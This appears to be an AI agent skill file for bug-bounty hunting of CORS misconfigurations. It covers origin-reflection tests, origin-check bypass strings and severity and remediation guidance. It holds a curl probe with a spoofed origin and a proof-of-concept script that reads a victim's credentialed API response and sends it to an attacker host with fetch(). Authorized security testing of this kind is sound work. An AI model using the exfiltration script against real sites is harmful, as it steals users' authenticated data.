---
name: bb-cors
description: Hunt CORS misconfigurations — origin-reflection with credentials, null-origin trust, weak prefix/suffix/substring origin checks, trailing-dot and subdomain-trust abuse, and pre-flight gaps. Confirms real impact (credentialed cross-origin read) before reporting. Use whenever the user mentions CORS, Access-Control-Allow-Origin, cross-origin resource sharing, ACAO/ACAC, origin reflection, or "can another site read this API response".
---

# CORS Misconfiguration Hunter

Only CORS that lets an attacker site read a **credentialed** response is impactful. The signature bug: the server **reflects** an arbitrary `Origin` AND sets `Access-Control-Allow-Credentials: true`. `ACAO: *` cannot be combined with credentials, so wildcard-only is usually informational.

## Core test
```
curl -s -I https://api.target.com/me -H "Origin: https://evil.tld" \
  | grep -i 'access-control-allow-'
```
- **Reflected origin + ACAC:true** = exploitable. **ACAO: null + ACAC:true** = exploitable via sandboxed iframe.

## Origin-check bypasses (attack the string logic)
- **Suffix/"endsWith"**: `https://attacker-target.com`, `https://evil.tld/target.com` (if contains-check), `https://targetXcom.evil.tld`.
- **Prefix/"startsWith"**: `https://target.com.evil.tld`.
- **Substring**: `https://nottarget.com`, `https://target.com.evil.net`.
- **Trailing dot / case**: `https://target.com.`, `https://TARGET.com`.
- **Scheme/port gaps**: `http://` vs `https://`, nonstandard ports the allowlist forgot.
- **null origin**: force `Origin: null` via `<iframe sandbox="allow-scripts" srcdoc=...>`, `data:`/`blob:` navigation, or redirect chains.
- **Trusted subdomain**: if any subdomain is reflected and you control one (XSS or subdomain takeover), use it as the origin.

## Pre-flight considerations
- For non-simple requests, check whether the pre-flight (`OPTIONS`) is validated the same way; some servers reflect on GET but not OPTIONS (or vice-versa).

## Impact PoC
```html
<script>
fetch("https://api.target.com/me", {credentials:"include"})
  .then(r => r.text())
  .then(d => fetch("https://attacker.tld/?x=" + encodeURIComponent(d)));
</script>
```
- Host off-origin; confirm you receive the victim's authenticated data. That's the proof.

## Workflow
1. Enumerate credentialed API endpoints (authenticated browsing / js-recon).
2. Send varied `Origin` values; look for reflection + `ACAC:true`.
3. If strict, attack the check with the bypass set above (null, prefix/suffix, subdomain).
4. Prove with an off-origin fetch that exfiltrates real data from a test account.

## Tooling
- `corsy`, `nuclei` CORS templates, or the recon `--active-checks` CORS module for bulk triage; Burp to craft origins.

## Verdict + evidence
- Deliverable: request/response showing reflected origin + ACAC:true, AND the off-origin PoC reading real data.
- Severity: High when it reads sensitive credentialed data / enables ATO; Low/Info for wildcard-without-credentials or non-sensitive endpoints.
- Remediation: strict origin allowlist (exact match), never reflect arbitrary origins with credentials, don't trust `null`.
